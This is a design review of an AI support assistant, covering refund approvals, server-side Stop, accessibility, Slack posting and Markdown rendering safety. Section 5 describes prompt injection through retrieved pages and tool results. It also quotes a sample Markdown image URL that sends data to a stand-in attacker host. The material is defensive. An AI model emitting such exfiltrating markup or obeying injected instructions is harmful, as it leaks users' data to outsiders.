# Review of the support assistant design before Friday

The design is not ready. Two of the six points (the refund tool and the Stop button) can cost the business money or leave the server working after the user has stopped it, and the Slack and Markdown points can flood a channel or open a cross-site scripting hole. Below is the list in priority order, with the change I would make and how I would check it. I have not run anything; this is a review of the design as written.

## 1. The refund tool runs without approval and offers a false Undo (point 3)

`refund_order` moves money and cannot be undone by a toast. A refund issued to a card is not recalled by a link that lasts 10 seconds, so the "Undo" is a promise the product cannot keep. It also means the agent can issue a refund on a model's own proposal, with no check that the user asked for that order, that amount, or that refund.

Change:

- Classify `refund_order` as side-effecting. It must show an approval card before it runs.
- The card shows the order number, the amount and currency, the customer, the payment method the refund goes to, and the consequence: "This cannot be undone from here." Buttons read "Issue refund of $X" and "Don't refund". No Undo link afterwards.
- Approval binds the exact arguments shown. If the agent changes the amount or the order, the card returns to pending.
- Deny returns a result to the agent saying the user declined, and the run carries on: it replies, offers an alternative or asks what to do.
- A timeout or dropped connection during the refund leaves the outcome unknown. Show "Unknown: the refund may have been issued" with a "Check status" action that reads the payment system. Do not offer retry until the outcome is known, or a retry may refund twice.
- Add a server-side limit on refund amount and rate, so an approval is not the only control.

Check: for `refund_order`, a test where Deny is pressed (the agent hears the denial and the order is untouched); a test where the amount is edited after approval (the card goes back to pending); a forced timeout after the refund call (the card shows Unknown, not Retry); and confirmation in the payment system that each test issued at most one refund.

## 2. Stop hides the reply but does not stop the work (point 2)

`controller.abort()` closes the client's fetch. It does not tell the server to stop. The model keeps generating (and the provider bills for it), any tool in progress keeps running, and the server caches a full answer the user said they did not want. The design treats the stop as a view change, which is the failure the stop control exists to prevent.

Change, end to end:

1. The client aborts the stream and shows "Stopping" at once.
2. The client calls a server cancel with the run identifier. The server cancels the model request and any running tool.
3. A tool that has already committed an effect is reported with its real outcome ("the refund was already issued"), not "cancelled".
4. The partial reply is stored, marked as stopped, so history matches what the user saw.
5. The UI moves to "Cancelled" only when the server confirms, or after a short deadline it says "Stop requested" until confirmed.

Make Stop idempotent, and bind Escape to Stop while a run is active and focus is in the chat. Drop the server-side answer cache for stopped runs, or keep it but never present it as the reply to a new question the user did not ask.

Check: stop during thinking, during streaming and during a tool call. Read the server log and the provider's usage record for each, and confirm generation and the tool both ended. Record stop latency from press to server confirmation.

## 3. Streaming is announced token by token (point 1)

`aria-live="assertive"` on the message bubble makes a screen reader read every token, and it interrupts whatever the user is reading. It is the worst choice for this element.

Change:

- Keep the streamed text out of any live region. Put a visually hidden `role="status"` element in the page from the start and write short state changes into it: "Assistant is replying", "Looking up order", "Reply complete".
- Mark the message container `aria-busy="true"` while it streams and `false` when it ends.
- Announce once at the start and once at the end. Use assertive only for things the user must act on or failures: an approval request, an error, going offline.
- Stream into a block that grows downward, keep Stop and the action row in fixed positions, and follow new text only while the user is at the bottom. Show "Jump to latest" when they have scrolled up.
- Respect reduced motion: no caret blink or shimmer.

Check: a screen reader pass over one full conversation (each state heard once, no tokens read), and keyboard-only use of send, stop, approve, deny, copy and branch switch.

## 4. Slack posts a message per chunk and an unclear error (point 5)

A new message per 50-token chunk floods the channel, notifies everyone on each post, and will hit Slack's rate limits. When the rate limits block the bot, every user of the bot is affected, not just this one. "Something went wrong" in the channel helps nobody and embarrasses the person who asked.

Change:

- Reply in a thread under the user's message. Post one message and update it in place, throttled to Slack's edit rate, with the final edit always containing the full reply. Show "Thinking", then the growing text, then the finished reply with a footer.
- Split long replies at paragraph or code-block boundaries and number the parts.
- Send errors privately to the person who asked (an ephemeral message), with a short reference code. Do not post stack traces or internal IDs. Never post in the channel.
- Escape model and user text so it cannot form `@channel` or `@everyone`.
- Refund approval cards go to the requester's direct message, not the channel. Only the requester, or someone with the right role, can approve; anyone else gets a private "You can't approve this". Acknowledge button presses within Slack's deadline, then do the work and edit the card to show who decided and when, with the buttons removed.
- Verify request signatures and drop duplicate event deliveries by event ID, so a redelivered "refund this" does not refund twice.

Check: run one conversation in a test channel and count the messages posted (expect one), check the edit rate in logs, confirm an induced error goes only to the requester, and try an approval click from a second user.

I would confirm the current Slack limits in Slack's own documentation before relying on any number.

## 5. Raw HTML in the Markdown renderer (point 6)

Enabling raw HTML so the model can colour table cells lets any text the model has read run as HTML in the web app. The model reads retrieved pages and tool results, so an attacker can plant instructions or markup there. Model output is untrusted.

Change:

- Turn raw HTML off in the Markdown renderer. Use an escaping renderer.
- For table colours, have the server return a structured value (for example `status: "high"`) and map it to a class you ship, rather than letting the model write markup.
- Show the full destination of each link on hover or focus. Allow only `https`, `mailto` and app routes. Drop `javascript:` and `data:` links.
- Do not auto-load remote images in model output. A Markdown image URL is fetched as soon as it renders, so `![x](https://attacker.example/?q=...)` can send data out without a click.
- Do not let model text trigger a tool call. Tool calls come only through the structured tool channel.

Check: run `python3 <skill-folder>/scripts/render_safety_scan.py <src-folder>` and clear every `high` finding. Then script a hostile conversation with raw HTML, a remote image with data in the query string, and a `javascript:` link. The pass condition is that nothing executes, loads or navigates on its own, and the content still shows as text.

## 6. Missing states and no states spec

The design lists no rate-limited, offline, cancelled or unknown-outcome states, no approval expiry, and no error with a stated next step. Before building the screens, write a states spec for each surface (web and Slack separately) and run `chat_states_check.py` until it exits 0. Require that Stop exists in thinking, streaming and tool running, that side-effecting tools have Approve and Deny paths, and that no state is a dead end.

The minimum before Friday is: Stop that cancels server work, an approval card for the refund with Deny and no false Undo, the live-region fix, a single updated Slack message, and raw HTML off. Items 1 to 5 should be done before any users see the bot. The rest can follow in the first week, but the offline and rate-limit states should be in the spec before launch.

## How I would check the result overall

- Run the states checker and the render safety scan. The ship gate needs both clean (no `high` findings).
- Walk every state in the running product: force it with a slow test model, a tool stub that waits, a dropped connection, and a rate-limit response. Record what was seen, what a screen reader announced, and where each exit led.
- Reload during a long run and during a pending approval. The run and the card should come back, and nothing should run twice.
- Read real or scripted transcripts end to end, with tool calls and states shown. Measure task success from the outcome, approval quality (could the user tell what they approved), stop latency and recovery.
- Do not ship on impressions. "It feels fast" hides a stop that did not stop and an approval nobody could read.

If any of these checks cannot be run before Friday, record it as unverified and say so to the team, rather than leaving it out.
